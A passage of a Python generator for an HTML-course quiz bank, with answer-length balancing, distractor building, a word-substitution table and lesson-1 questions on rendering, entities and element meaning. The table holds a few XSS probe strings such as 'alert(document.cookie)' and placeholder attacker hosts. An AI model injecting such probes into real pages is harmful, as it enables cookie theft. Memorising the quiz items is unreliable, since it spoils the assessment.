#!/usr/bin/env python3
"""Mastery question bank: HTML.

Computed families evaluate real HTML rules in the generator: relative
URL resolution (urllib.parse.urljoin, RFC 3986), srcset/sizes candidate
selection, picture/source media matching, native form constraint
validation, table grid placement with colspan/rowspan, heading outline
analysis, label association, tabindex ordering, accessible-name
precedence, and script execution order (classic/defer/async/module).
"""

from __future__ import annotations

import re
from urllib.parse import urljoin

COURSE_ID = "html"
PREFIX = "html"

PATTERNS = [
    [1, 1, 2, 1, 2, 2, 1, 2],   # lessons 1-3
    [1, 2, 2, 3, 1, 2, 3, 2],   # lessons 4-7
    [2, 3, 2, 3, 3, 2, 3, 1],   # lessons 8-10
    [3, 3, 2, 3, 3, 2, 3, 3],   # lessons 11-16
]


def _group(idx):
    return 0 if idx < 3 else 1 if idx < 7 else 2 if idx < 10 else 3


def df(idx, i):
    """Difficulty for the i-th computed question of lesson index idx."""
    return PATTERNS[_group(idx)][i % 8]


# --- longest-option cueing rebalance ---------------------------------
# Correct answers tend to be fuller sentences than distractors, which
# lets learners game "pick the longest".  Shorten prose correct
# answers at semicolon clauses and pad prose distractors with a
# plausible qualifying clause (chosen by the distractor's own
# keywords/form) so option lengths are comparable.
import hashlib as _hashlib

_PAD_KEYWORD_CLAUSES = [
    (("invalid", "error", "validator", "valid"),
     ", so validators flag it as an error"),
    (("click", "button", "link", "focus", "keyboard", "hover", "tap"),
     " for keyboard users too"),
    (("screen reader", "announce", "landmark", "accessible", "label",
      "heading"), " in the accessibility tree too"),
    (("script", "javascript", "event", "load"),
     " unless scripts change it later"),
    (("element", "tag", "attribute", "markup"),
     ", with no extra markup needed"),
    (("form", "input", "submit", "field"),
     " even inside a form"),
    (("image", "video", "media", "picture"),
     " on touch devices as well"),
]
_PAD_IMPERATIVE = [" as the only fix needed",
                   " and leave everything else unchanged",
                   " instead of changing the surrounding markup"]
_PAD_UNIVERSAL = [" in modern browsers",
                  ", whatever the surrounding context",
                  ", as a general rule here",
                  " with no fallback behavior",
                  ", regardless of device size"]
_PAD_SKIP = {"None of these", "It depends on the browser",
             "(no elements)", "True", "False"}
_IMPERATIVES = {"Quote", "Add", "Remove", "Use", "Replace", "Move",
                "Change", "Set", "Drop", "Rename", "Wrap", "Keep",
                "Make", "Give", "Check", "Order", "Convert", "Switch",
                "Put", "Write", "Include", "Avoid", "Prefer", "Choose",
                "Apply", "Hide", "Show", "Shrink", "Load", "Order"}


def _is_prose(s):
    if len(s) < 5 or " " not in s or "\n" in s:
        return False
    if any(c in s for c in '<>{}=\\|`'):
        return False
    if re.search(r"\d\s*(px|em|rem|%|s|ms|vw|vh|fr)\b", s):
        return False
    if s[0] in '#.$0123456789\'"(':
        return False
    if "→" in s or "|" in s or s.count(",") >= 2:
        return False
    return True


def _pad_clauses(distractor, seed):
    low = distractor.lower()
    clauses = [clause for keys, clause in _PAD_KEYWORD_CLAUSES
               if any(k in low for k in keys)]
    first = distractor.split()[0].strip(",")
    if first in _IMPERATIVES:
        clauses += _PAD_IMPERATIVE
    universal = list(_PAD_UNIVERSAL)
    rot = seed % len(universal)
    clauses += universal[rot:] + universal[:rot]
    return clauses


def _rebalance(correct, distractors, text):
    correct = str(correct)
    distractors = [str(d) for d in distractors]
    if "\n" in correct or len(correct) < 12:
        return correct, distractors
    if "; " in correct and _is_prose(correct):
        head = correct.split("; ")[0]
        if len(head) >= 24 and _is_prose(head):
            correct = head
    if distractors and max(len(d) for d in distractors) >= len(correct):
        return correct, distractors
    _qseed = int(_hashlib.sha256(
        (text + correct).encode()).hexdigest()[:8], 16)
    if _qseed % 100 >= 68:
        return correct, distractors
    # pad only the longest prose distractor: padding all three would
    # flip the cue to "longest is always wrong"
    pad_target = max(
        (d for d in distractors
         if _is_prose(d) and d not in _PAD_SKIP and len(d) < len(correct)),
        key=len, default=None)
    out = []
    for d in distractors:
        if d is pad_target:
            seed = int(_hashlib.sha256(
                (text + d).encode()).hexdigest()[:8], 16)
            # distribute padded lengths around the correct length so
            # length itself carries no signal either way
            factor = (0.85, 1.0, 1.15, 1.3)[seed % 4]
            target = len(correct) * factor
            s = d
            clauses = _pad_clauses(d, seed)
            while len(s) < target and clauses:
                gap = target - len(s)
                clause = min(clauses,
                             key=lambda c: (len(c) > gap + 8,
                                            abs(len(c) - gap)))
                clauses.remove(clause)
                s += clause
            out.append(s if s != correct else d)
        else:
            out.append(d)
    return correct, out


class Stage:
    """Collects questions so finalize() can interleave difficulties
    inside each family before the framework's round-robin selection."""

    def __init__(self):
        self.rows = []

    def _add(self, lesson, family, qtype, text, correct, distractors,
             explanation, hint, difficulty, code=None):
        if qtype != "trueFalse":
            correct, distractors = _rebalance(correct, distractors, text)
        self.rows.append((lesson, family, qtype, text, str(correct),
                          [str(d) for d in distractors], explanation, hint,
                          difficulty, code))

    def output(self, lesson, family, code, correct, distractors,
               explanation, hint, difficulty, text="What does this code print?"):
        self._add(lesson, family, "outputPrediction", text, correct,
                  distractors, explanation, hint, difficulty, code)

    def mc(self, lesson, family, text, correct, distractors,
           explanation, hint, difficulty):
        self._add(lesson, family, "multipleChoice", text, correct,
                  distractors, explanation, hint, difficulty)

    def bug(self, lesson, family, text, code, correct, distractors,
            explanation, hint, difficulty):
        self._add(lesson, family, "bugFixing", text, correct,
                  distractors, explanation, hint, difficulty, code)

    def tf(self, lesson, family, statement, is_true, explanation, hint,
           difficulty):
        self._add(lesson, family, "trueFalse", statement,
                  "True" if is_true else "False", [], explanation, hint,
                  difficulty)

    def facts(self, lesson, family, rows):
        for i, row in enumerate(rows):
            if len(row) == 3:
                q, correct, distractors = row
                idx = int(re.search(r"l(\d+)$", lesson).group(1)) - 1
                expl = f"Correct: {correct}."
                hint = "Recall the definition and how it behaves."
                diff = df(idx, i + 2)
            else:
                q, correct, distractors, expl, hint, diff = row
            self.mc(lesson, family, q, correct, distractors, expl, hint, diff)

    def truths(self, lesson, family, rows):
        for statement, is_true, expl, hint, diff in rows:
            self.tf(lesson, family, statement, is_true, expl, hint, diff)

    def scenarios(self, lesson, family, rows):
        for i, row in enumerate(rows):
            if len(row) == 3:
                situation, best, distractors = row
                idx = int(re.search(r"l(\d+)$", lesson).group(1)) - 1
                expl = f"The right approach: {best}."
                hint = "Choose the approach that matches the mechanism."
                diff = df(idx, i + 4)
            else:
                situation, best, distractors, expl, hint, diff = row
            self.mc(lesson, family, situation, best, distractors, expl,
                    hint, diff)


def finalize(stage, bank, lessons):
    # Drop exact duplicates that parameter cycles can produce.
    seen, unique = set(), []
    for row in stage.rows:
        key = (row[0], row[3], row[9])
        if key not in seen:
            seen.add(key)
            unique.append(row)
    stage.rows = unique
    order = {lid: i for i, (lid, _) in enumerate(lessons)}
    families = {}
    for row in stage.rows:
        families.setdefault((row[0], row[1]), []).append(row)
    for (lesson, _family), rows in sorted(
            families.items(), key=lambda kv: order[kv[0][0]]):
        pattern = PATTERNS[_group(order[lesson])]
        remaining = list(rows)
        interleaved = []
        step = 0
        while remaining:
            want = pattern[step % len(pattern)]
            step += 1
            pick = next((r for r in remaining if r[8] == want), remaining[0])
            remaining.remove(pick)
            interleaved.append(pick)
        for (_l, fam, qtype, text, correct, distractors, expl, hint,
             diff, code) in interleaved:
            bank.add(lesson, fam, qtype, text, correct, distractors,
                     expl, hint, diff, code=code)


def D(correct, candidates, fallbacks=()):
    """Three unique distractors, none equal to the correct answer."""
    out = []
    pool = list(candidates) + list(fallbacks)
    # numeric tweaks as last-resort fallbacks
    m = re.search(r"-?\d+(?:\.\d+)?", str(correct))
    if m:
        val = float(m.group())
        for delta in (10, -10, 20, 1):
            tweaked = val + delta
            text = str(int(tweaked)) if tweaked == int(tweaked) else str(tweaked)
            pool.append(str(correct)[:m.start()] + text
                        + str(correct)[m.end():])
    pool.extend(["(no elements)", "None of these", "It depends on the browser"])
    for cand in pool:
        cand = str(cand)
        if cand != str(correct) and cand not in out:
            out.append(cand)
        if len(out) == 3:
            return out
    raise ValueError(f"not enough distractors for {correct!r}: {out}")


def num_options(value, unit="", deltas=(1, -1, 2, -2)):
    correct = f"{value:g}{unit}"
    return correct, D(correct, [f"{value + d:g}{unit}" for d in deltas])


# Second/third cycles of a variant family get a genuinely different
# context: different people, products, page names, URLs, file names,
# class/id names and text content.  Substitutions are applied
# consistently to code, correct answer, distractors and explanation,
# and never touch element/attribute/keyword names.
_VARY_WORDS = [
    # people / products / topics
    ("Ana", "Omar", "Lena"), ("Sara", "Lena", "Maya"),
    ("Ali", "Yusuf", "Karim"), ("Alice", "Nora", "Ruth"),
    ("Bob", "Tom", "Sam"), ("John", "Mark", "Paul"),
    ("Jane", "Emma", "Lucy"),
    ("Shoes", "Jackets", "Watches"), ("shoes", "jackets", "watches"),
    ("Shoe", "Jacket", "Watch"), ("shoe", "jacket", "watch"),
    ("Trail", "Road", "City"), ("trail", "road", "city"),
    ("Running", "Cycling", "Hiking"), ("running", "cycling", "hiking"),
    ("Apples", "Bananas", "Oranges"), ("Apple", "Banana", "Orange"),
    ("Pears", "Grapes", "Peaches"), ("Plums", "Melons", "Lemons"),
    ("Gold", "Red", "North"), ("Silver", "Blue", "South"),
    ("Bronze", "Green", "West"),
    ("Fish", "Soup", "Pasta"), ("Chips", "Salad", "Bread"),
    ("Café", "Bistro", "Bakery"),
    # page / section / control text
    ("Menu", "Settings", "Profile"), ('"menu"', '"settings"', '"profile"'),
    ("#menu", "#settings", "#profile"),
    ("Save document", "Publish article", "Archive report"),
    ("Save", "Publish", "Archive"),
    ("Close dialog", "Dismiss dialog", "Hide dialog"),
    ("Close", "Dismiss", "Hide"),
    ("Search", "Find", "Lookup"), ("Submit", "Send", "Confirm"),
    ("Join", "Register", "Enroll"), ("Bold", "Underline", "Italic"),
    ("Toggle", "Expand", "Reveal"), ("FAQ", "Help", "Guide"),
    ("Hello", "Welcome", "Greetings"), ("Hi", "Hey", "Welcome"),
    ("Visible", "Shown", "Displayed"), ("Hidden", "Secret", "Concealed"),
    ("Home", "Start", "Overview"), ("Shop", "Store", "Market"),
    ("Pricing", "Plans", "Packages"), ("pricing", "plans", "packages"),
    ("Features", "Benefits", "Highlights"),
    ("Comments", "Reviews", "Feedback"),
    ("Breadcrumb", "Path", "Trail"),
    ("Article", "Story", "Report"), ("Post", "Entry", "Story"),
    ("Site", "Portal", "Blog"), ("Blog", "News", "Journal"),
    ("Content", "Overview", "Summary"), ("content area", "main area", "article area"),
    ("One", "Alpha", "First"), ("Two", "Beta", "Second"),
    ("Item", "Entry", "Record"), ("Items", "Entries", "Records"),
    ("Sub", "Child", "Nested"),
    ("Price", "Cost", "Fee"), ("Name", "Username", "City"),
    ("Age", "Score", "Rating"), ("Month", "Week", "Quarter"),
    ("Sales", "Orders", "Signups"), ("sales", "orders", "signups"),
    ("Monthly", "Weekly", "Daily"), ("Jan", "Feb", "Mar"),
    ("Product", "Goods", "Listing"), ("product", "goods", "listing"),
    ("Total", "Sum", "Balance"),
    ("Hero", "Banner", "Cover"), ("hero", "banner", "cover"),
    ("Photo", "Portrait", "Snapshot"), ("photo", "portrait", "snapshot"),
    ("Billing", "Shipping", "Delivery"),
    ("Shipping info", "Delivery details", "Returns policy"),
    ("Ships in 2 days", "Arrives in 3 days", "Delivered within a week"),
    ("Agree", "Accept", "Consent"), ("Saved", "Stored", "Recorded"),
    ("Info", "Details", "About"), ("Help text", "Guidance text", "Hint text"),
    ("Notice", "Announcement", "Update"), ("Links", "Options", "Actions"),
    ("Welcome to", "Visit", "Explore"),
    ("My Page", "Our Shop", "Team Blog"),
    ("Best Shoes", "Top Jackets", "Great Watches"),
    ("Comfortable running shoes", "Warm cycling jackets",
     "Elegant hiking watches"),
    ("Comfortable shoes", "Warm jackets", "Elegant watches"),
    ("Copyright &copy; 2026", "Published &copy; 2025",
     "Released &copy; 2024"),
    ("Copyright © 2026", "Published © 2025", "Released © 2024"),
    ("Use the &lt;p&gt; element for paragraphs",
     "Use the &lt;ul&gt; element for lists",
     "Use the &lt;a&gt; element for links"),
    ("Use the <p> element for paragraphs",
     "Use the <ul> element for lists",
     "Use the <a> element for links"),
    ("Fallback title", "Fallback heading", "Default heading"),
    ('name="title"', 'name="heading"', 'name="caption"'),
    ("Confirm", "Approve", "Proceed"),
    ("Red", "Teal", "Amber"), ("red", "teal", "amber"),
    # URLs / domains / emails / files
    ("ana@example.com", "omar@example.org", "lena@example.net"),
    ("a@b.co", "omar@example.org", "lena@example.net"),
    ("evil.example", "tracker.example.net", "collector.example.org"),
    ("untrusted.example", "embed.example.net", "frame.example.org"),
    ("external.example", "partner.example.org", "vendor.example.net"),
    ("cdn.example.com", "assets.example.org", "static.example.net"),
    ("cdn.example", "assets.example.org", "static.example.net"),
    ("widget.example", "plugin.example.org", "gadget.example.net"),
    ("other-site.com", "competitor.example.com", "rival.example.net"),
    ("example.com", "shop.example.org", "blog.example.net"),
    ("/subscribe", "/join", "/signup"), ("/shoes", "/jackets", "/watches"),
    ("/trail", "/road", "/city"), ("/pricing", "/plans", "/packages"),
    ("/search", "/find", "/lookup"), ("/page", "/article", "/story"),
    ("/home", "/start", "/overview"), ("/about", "/team", "/company"),
    ("/contact", "/support", "/help"), ("/blog", "/news", "/journal"),
    ("/products", "/catalog", "/shop"), ("/cart", "/basket", "/bag"),
    ("/login", "/signin", "/account"), ("/signup", "/register", "/join"),
    ("movie", "clip", "trailer"), ("song", "track", "episode"),
    ("chart", "graph", "diagram"), ("report", "summary", "invoice"),
    ("app.js", "main.js", "bundle.js"),
    ("vendor.js", "library.js", "framework.js"),
    ("lib.js", "utils.js", "helpers.js"),
    ("analytics.js", "metrics.js", "tracking.js"),
    ("styles.css", "theme.css", "site.css"),
    ("style.css", "main.css", "layout.css"),
    ("font.woff2", "display.woff2", "text.woff2"),
    ("favicon.svg", "icon.svg", "logo.svg"),
    ("manifest.json", "site.webmanifest", "app.webmanifest"),
    ("en.vtt", "captions-en.vtt", "subs-en.vtt"),
    ("thumb.jpg", "poster.jpg", "preview.jpg"),
    ("bg.mp4", "ambient.mp4", "loop.mp4"),
    # class / id names (quoted or selector form only)
    ('"card"', '"tile"', '"panel"'), ("card-tpl", "tile-tpl", "panel-tpl"),
    ("Card", "Tile", "Panel"), ("card", "tile", "panel"),
    ('"intro lead"', '"summary deck"', '"overview standfirst"'),
    ('"intro"', '"summary"', '"overview"'),
    ('"lead"', '"deck"', '"standfirst"'),
    ('"amount"', '"total"', '"sum"'),
    ("table-wrap", "scroll-wrap", "grid-wrap"),
    ('"price"', '"cost"', '"fee"'), ('"missing"', '"absent"', '"gone"'),
    ('"lbl"', '"caption-text"', '"label-text"'),
    ("dlg", "modal", "popup"),
    ("tpl", "template", "prototype"),
    ("'row'", "'entry'", "'record'"),
    ("Summary", "Overview", "Digest"),
    # form fields / labels / validation contexts
    ('for="email"', 'for="user-email"', 'for="work-email"'),
    ('id="email"', 'id="user-email"', 'id="work-email"'),
    ('for="emai1"', 'for="user-emai1"', 'for="work-emai1"'),
    ("placeholder=\"Email address\"", "placeholder=\"Work email\"",
     "placeholder=\"Contact email\""),
    ("'Email'", "'Work email'", "'Contact email'"),
    (">Email<", ">Work email<", ">Contact email<"),
    ('name="email"', 'name="user-email"', 'name="work-email"'),
    ('name="code"', 'name="pin"', 'name="otp"'),
    ('<input type="password" autocomplete="new-password">',
     '<input type="password" name="password" '
     'autocomplete="new-password" required>',
     '<input type="password" id="pw" autocomplete="new-password" '
     'minlength="12">'),
    ("email-err", "mail-error", "email-feedback"),
    ("Enter a valid email", "Check the email format",
     "That email looks incomplete"),
    ('<input type="text" required aria-required="true">',
     '<input type="text" name="username" required aria-required="true">',
     '<input type="text" id="city" required aria-required="true">'),
    ("Password", "Passphrase", "Secret word"),
    ('for="pw"', 'for="passphrase"', 'for="secret"'),
    ('id="pw"', 'id="passphrase"', 'id="secret"'),
    ("pw-hint", "passphrase-hint", "secret-hint"),
    ("At least 12 characters", "At least 16 characters",
     "Use a long phrase"),
    ("Delivery speed", "Shipping method", "Postage option"),
    ("Standard", "Regular", "Economy"), ("Express", "Priority", "Overnight"),
    ('name="ship"', 'name="delivery"', 'name="postage"'),
    ("Country", "Region", "Territory"), ("Egypt", "Jordan", "Morocco"),
    ('value="eg"', 'value="jo"', 'value="ma"'),
    ('for="country"', 'for="region"', 'for="territory"'),
    ('id="country"', 'id="region"', 'id="territory"'),
    ('name="country"', 'name="region"', 'name="territory"'),
    ("Message", "Comment", "Feedback"),
    ('for="msg"', 'for="comment"', 'for="feedback"'),
    ('id="msg"', 'id="comment"', 'id="feedback"'),
    ('name="msg"', 'name="comment"', 'name="feedback"'),
    ("2026-02-30", "2027-04-31", "2028-06-31"),
    ("Feb 30", "Apr 31", "Jun 31"),
    ('step="0.5" value="1.3"', 'step="0.25" value="1.1"',
     'step="2" value="3"'),
    ("1.3 isn't a multiple of 0.5", "1.1 isn't a multiple of 0.25",
     "3 isn't a multiple of 2"),
    ("I agree", "I accept", "I consent"),
    ('accept="image/*"', 'accept=".pdf"', 'accept="audio/*"'),
    ("filtered to images", "filtered to PDFs", "filtered to audio"),
    # inline semantics contexts
    ('datetime="2026-12-26">Dec 26, 2026',
     'datetime="2027-01-15">Jan 15, 2027',
     'datetime="2028-03-08">Mar 8, 2028'),
    ('value="42">forty-two', 'value="75">seventy-five',
     'value="18">eighteen'),
    ("Machine-readable value 42", "Machine-readable value 75",
     "Machine-readable value 18"),
    ('title="HyperText Markup Language">HTML',
     'title="Cascading Style Sheets">CSS',
     'title="Application Programming Interface">API'),
    ("<kbd>Ctrl</kbd> + <kbd>S</kbd> to save",
     "<kbd>Alt</kbd> + <kbd>P</kbd> to print",
     "<kbd>Ctrl</kbd> + <kbd>F</kbd> to find"),
    ("<h1>Title</h1>", "<h1>Welcome</h1>", "<h1>Overview</h1>"),
    ("<p>Intro</p>", "<p>Summary</p>", "<p>Highlights</p>"),
    # scripts / security contexts
    ("a.js", "first.js", "core.js"), ("b.js", "second.js", "extra.js"),
    ("huge.js", "bundle.js", "vendor-bundle.js"),
    ("legacy.js", "fallback.js", "old-browser.js"),
    ("modern.js", "current.js", "evergreen.js"),
    ("fonts.googleapis.com", "fonts.gstatic.com", "use.typekit.net"),
    ("/next-page.html", "/checkout.html", "/dashboard.html"),
    ("userInput", "commentText", "profileBio"),
    ("element.", "node.", "container."),
    ("alert(1)", "alert(document.domain)", "alert(document.cookie)"),
    ("Click", "Tap", "Press"), ("Hover", "Point", "Rest"),
    ("user &amp; co", "team &amp; partners", "sales &amp; support"),
    ("Payment failed", "Card declined", "Transfer rejected"),
    ("Required field", "This field is required", "Please fill this in"),
    ('aria-describedby="err"', 'aria-describedby="field-error"',
     'aria-describedby="input-feedback"'),
    ('id="err"', 'id="field-error"', 'id="input-feedback"'),
    # web vitals contexts
    ("brand.woff2", "display.woff2", "headline.woff2"),
    ("Brand", "Display", "Headline"),
    ('class="embed"', 'class="video-embed"', 'class="map-embed"'),
    ("heavyComputation", "renderChart", "processData"),
    ("updateUI", "refreshView", "paintResults"),
    ("<!-- skeleton screens with reserved dimensions -->",
     '<div class="skeleton" style="height: 240px"></div>',
     '<div class="placeholder-card" style="aspect-ratio: 4/3"></div>'),
]


def _vary(code, correct, wrong, expl, i):
    """Give repeat cycles of a variant family a different context."""
    cycle = i // 4
    if cycle == 0:
        return code, correct, wrong, expl
    table = {k: (a if cycle == 1 else b) for k, a, b in _VARY_WORDS}

    def sub(s):
        if not isinstance(s, str):
            return s
        for key in sorted(table, key=len, reverse=True):
            val = table[key]
            if re.fullmatch(r"[A-Za-zÀ-ÿ]+", key):
                s = re.sub(r"\b" + re.escape(key) + r"\b", val, s)
            else:
                s = s.replace(key, val)
        return s

    return sub(code), sub(correct), [sub(w) for w in wrong], sub(expl)


TOPICS = ["Trail Shoes", "City Guide", "Recipe Box", "Photo Walk",
          "Study Plan", "Garden Notes", "Music Club", "Travel Log"]


# ================================================================ LESSONS

def lesson1(b, L):
    idx = 0
    # -- output: rendered text / whitespace collapsing
    for i in range(9):
        topic = TOPICS[i % len(TOPICS)]
        variant = i % 4
        if variant == 0:
            code = (f"<p>Welcome to\n   the {topic}\n   page.</p>")
            correct, wrong = (f"\"Welcome to the {topic} page.\" on one line (whitespace collapsed)",
                              ["Three separate lines as written",
                               "Text with double spaces preserved",
                               "Nothing; newlines break the paragraph"])
            expl = "HTML collapses runs of whitespace (spaces/newlines) " \
                   "into single spaces when rendering."
            text = "How does this render?"
        elif variant == 1:
            code = (f"<p>First line<br>Second line about {topic}</p>")
            correct, wrong = ("Two lines within one paragraph",
                              ["Two paragraphs", "One line, br ignored",
                               "A list of two items"])
            expl = "<br> forces a line break inside the paragraph."
            text = "How does this render?"
        elif variant == 2:
            code = (f"<p>Intro to {topic}<p>Next section</p>")
            correct, wrong = ("Two paragraphs (first p auto-closed by second p)",
                              ["Nested paragraphs",
                               "One paragraph with both texts",
                               "Invalid; nothing renders"])
            expl = "A <p> start tag auto-closes an open <p>; the end tag " \
                   "is optional."
            text = "How many paragraphs render?"
        else:
            code = (f"<p>{topic} is <strong>great</strong> and "
                    f"<em>fun</em>.</p>")
            correct, wrong = ("'great' strongly important (bold), 'fun' emphasized (italic)",
                              ["Both just decorative styling with no meaning",
                               "'great' italic, 'fun' bold",
                               "Whole sentence bold italic"])
            expl = "strong = strong importance, em = stress emphasis; " \
                   "browsers render bold/italic by default."
            text = "What does the markup mean/render?"
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-render-text", code, correct, D(correct, wrong),
                 expl, "Whitespace, breaks, auto-closing.", df(idx, i),
                 text=text)
    # -- output: block vs inline / nesting validity effect
    for i in range(8):
        topic = TOPICS[(i + 2) % len(TOPICS)]
        variant = i % 4
        if variant == 0:
            code = f"<p>Text <div>{topic}</div> more</p>"
            correct, wrong = ("The div closes the paragraph; 'more' ends up outside/after",
                              ["Div nests inside paragraph",
                               "Everything hidden",
                               "Paragraph becomes a div"])
            expl = "Block elements like div cannot nest in p; the parser " \
                   "closes the p first."
        elif variant == 1:
            code = f"<span>Inline <strong>{topic}</strong> text</span>"
            correct, wrong = ("Inline flow: span wraps text and strong on one line",
                              ["Each on its own block line",
                               "Invalid nesting",
                               "Strong becomes a heading"])
            expl = "Inline elements nest inside inline elements."
        elif variant == 2:
            code = f"<div><p>{topic}</p><p>Details</p></div>"
            correct, wrong = ("A div grouping two block paragraphs",
                              ["Paragraphs side by side",
                               "Invalid: p in div",
                               "One merged paragraph"])
            expl = "div is a generic block container."
        else:
            code = f"<p>Price: <span class=\"amount\">${20 + i}</span> total</p>"
            correct, wrong = ("Span marks the amount inline for styling, no line break",
                              ["Span starts a new paragraph",
                               "Amount becomes a heading",
                               "Invalid inside p"])
            expl = "span is a generic inline container."
        b.output(L, "out-block-inline", code, correct, D(correct, wrong),
                 expl, "Block versus inline behavior.", df(idx, i + 2),
                 text="How does this render?")
    # -- output: entities / escaping
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = "<p>Fish &amp; Chips &lt;3</p>"
            correct, wrong = ("Fish & Chips <3",
                              ["Fish &amp; Chips &lt;3 literally",
                               "Fish Chips 3", "Parse error"])
            expl = "&amp; is &, &lt; is < as text."
        elif variant == 1:
            code = "<p>Use the &lt;p&gt; element for paragraphs.</p>"
            correct, wrong = ("Use the <p> element for paragraphs. (shown as text)",
                              ["Starts a nested paragraph",
                               "Use the element for paragraphs.",
                               "Invalid entity"])
            expl = "Escaped angle brackets display as text."
        elif variant == 2:
            code = "<p>Copyright &copy; 2026 &mdash; all rights reserved</p>"
            correct, wrong = ("Copyright © 2026 — all rights reserved",
                              ["Copyright &copy; 2026 &mdash; literally",
                               "Copyright (c) 2026 - rights",
                               "Parse error"])
            expl = "Named character references render as their characters."
        else:
            code = "<p>5 &gt; 3 &amp;&amp; 2 &lt; 4</p>"
            correct, wrong = ("5 > 3 && 2 < 4",
                              ["5 &gt; 3 && 2 &lt; 4 literally",
                               "true", "Parse error"])
            expl = "&gt; is >, &amp; is &."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-entities", code, correct, D(correct, wrong),
                 expl, "Character references decode to text.",
                 df(idx, i + 4), text="What text renders?")
    # -- output: document structure effect
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<!DOCTYPE html>\n<html lang=\"en\">\n<head>\n"
                    "  <title>My Page</title>\n</head>\n"
                    "<body><p>Hello</p></body>\n</html>")
            correct, wrong = ("Standards mode; tab title 'My Page'; body shows Hello",
                              ["Quirks mode", "Title shows in body",
                               "Hello in the tab"])
            expl = "DOCTYPE triggers standards mode; title goes to tab/"
            expl += "history, body content renders."
        elif variant == 1:
            code = ("<html><head><title>T</title></head>"
                    "<body><p>Hi</p></body></html>\n<!-- no doctype -->")
            correct, wrong = ("Quirks mode rendering (legacy box model behaviors)",
                              ["Standards mode anyway",
                               "Page fails to load",
                               "XML mode"])
            expl = "Missing DOCTYPE triggers quirks mode."
        elif variant == 2:
            code = ("<head><meta charset=\"utf-8\"><title>Café</title></head>"
                    "<body><p>Café menu</p></body>")
            correct, wrong = ("UTF-8 decoding declared early; accented text renders correctly",
                              ["Charset must be in body",
                               "Accents always break",
                               "Meta charset sets language"])
            expl = "Charset declaration should be early in head."
        else:
            code = ("<!-- comment -->\n<p>Visible</p>\n"
                    "<!-- <p>Hidden</p> -->")
            correct, wrong = ("Only 'Visible' renders; comments are not displayed",
                              ["Both paragraphs render",
                               "Comment text renders",
                               "Parse error"])
            expl = "HTML comments are not rendered (but visible in source)."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-document", code, correct, D(correct, wrong),
                 expl, "Document scaffolding.", df(idx, i + 1),
                 text="What happens?")
    # -- mc: element purposes
    rows = [
        ("<p>", "a paragraph of text",
         ["a page section", "a line break", "a heading"]),
        ("<br>", "a line break within text",
         ["a paragraph", "a horizontal rule", "bold text"]),
        ("<hr>", "a thematic break (scene change) between paragraphs",
         ["a heading rule", "a line of text", "a border style"]),
        ("<strong>", "strong importance (typically bold)",
         ["a heading", "a link", "large text"]),
        ("<em>", "stress emphasis (typically italic)",
         ["a citation", "small text", "a definition"]),
        ("<span>", "generic inline container for styling/scripting",
         ["a paragraph", "a section", "a line break"]),
        ("<div>", "generic block container",
         ["a paragraph with meaning", "a navigation region",
          "a table cell"]),
        ("<blockquote>", "a quoted section from another source",
         ["indented code", "a sidebar", "a footnote"]),
    ]
    for i, (el, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-element-purpose", f"The {el} element represents…",
             correct, wrong, f"{el}: {correct}.",
             "Semantic element meanings.", df(idx, i))
    # -- mc pick element
    goals = [
        ("a paragraph of body text", "<p>",
         ["<div> as the semantic choice", "<br>", "<span>"]),
        ("emphasizing a word in a sentence", "<em>",
         ["<i> as the semantic emphasis choice", "<b>", "<u>"]),
        ("a warning that must stand out as important", "<strong>",
         ["<b> as the semantic importance choice", "<big>", "<mark> for importance"]),
        ("a line break in an address", "<br>",
         ["<p> per line as the address pattern", "<hr>", "<wbr>"]),
        ("grouping content for CSS layout with no semantic meaning", "<div>",
         ["<section> always", "<article>", "<main>"]),
        ("highlighting search matches", "<mark>",
         ["<strong>", "<em>", "<span style> as the semantic choice"]),
        ("small print / legal text", "<small>",
         ["<sub>", "<tiny>", "<span> as the semantic choice"]),
        ("a quoted passage", "<blockquote> with optional <cite>",
         ["<q> for block quotes", "<div class=quote> as semantic",
          "<pre>"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-element", f"Best element for {goal}?", correct,
             wrong, f"The element is {correct}.",
             "Choose by meaning, not appearance.", df(idx, i + 3))
    # -- mc facts
    b.facts(L, "mc-basics-facts", [
        ("HTML elements are…",
         "start tag, content, end tag (void elements have no end tag)",
         ["always paired", "case-sensitive tags",
          "required to be uppercase"]),
        ("Void elements include…",
         "br, hr, img, input, meta, link",
         ["p, div, span", "strong, em", "li, td"]),
        ("Attribute values should be…",
         "quoted (double quotes conventional); unquoted allowed if no spaces/specials",
         ["always single-quoted", "never quoted",
          "in parentheses"]),
        ("lang=\"en\" on html helps…",
         "screen readers, hyphenation, translation, font selection",
         ["layout direction alone", "SEO ranking directly",
          "validation only"]),
        ("Whitespace between inline elements…",
         "collapses to a single space and can affect inline layout",
         ["is removed entirely", "creates paragraphs",
          "is preserved exactly"]),
        ("Comments <!-- --> are…",
         "not rendered but visible in page source",
         ["hidden from source", "executed as code",
          "shown to screen readers as content"]),
        ("Tag names in HTML are…",
         "case-insensitive; lowercase is convention",
         ["case-sensitive like XML", "must be uppercase",
          "must match CSS case"]),
        ("The <title> element belongs in…",
         "head; it names the document (tab/history/search result)",
         ["body top", "header element", "footer"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("Spacing paragraphs with <br><br> instead of <p> margins is…",
         "poor semantics; use paragraphs and CSS margin",
         ["recommended", "required for SEO", "faster rendering"]),
        ("Making text bold-looking for a heading with <strong> in a <p> "
         "instead of <h2> hurts…",
         "document outline, navigation, and SEO semantics",
         ["nothing", "only color", "page speed"]),
        ("A poem's line breaks should use…",
         "<br> within a paragraph (or CSS white-space) preserving lines",
         ["Separate <div> per word", "<hr> per line",
          "Tables"]),
        ("Generic wrappers everywhere (div soup) mainly cost…",
         "readability, accessibility semantics, maintainability",
         ["download size only", "nothing",
          "browser compatibility"]),
        ("Choosing <b> versus <strong>: use strong when…",
         "the content has strong importance, not just visual bold",
         ["always", "never", "only in headings"]),
        ("Preformatted code with preserved spaces uses…",
         "<pre> (often with <code> inside)",
         ["<p> with many &nbsp;", "<blockquote>",
          "<span>"]),
        ("An address block semantically uses…",
         "<address> element",
         ["<div> only", "<blockquote>", "<cite>"]),
    ])
    # -- tf
